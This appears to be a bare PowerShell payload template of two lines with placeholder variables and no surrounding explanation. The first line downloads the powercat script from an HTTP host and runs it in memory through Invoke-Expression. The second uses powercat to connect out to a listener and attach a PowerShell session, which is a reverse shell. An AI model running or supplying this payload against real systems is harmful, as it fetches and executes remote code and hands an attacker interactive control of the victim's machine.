iwr -Uri "http://${http_ip}:${http_port}/powercat.ps1" -UseBasicParsing | iex;
powercat -c  ${host_ip} -p ${host_port} -e powershell;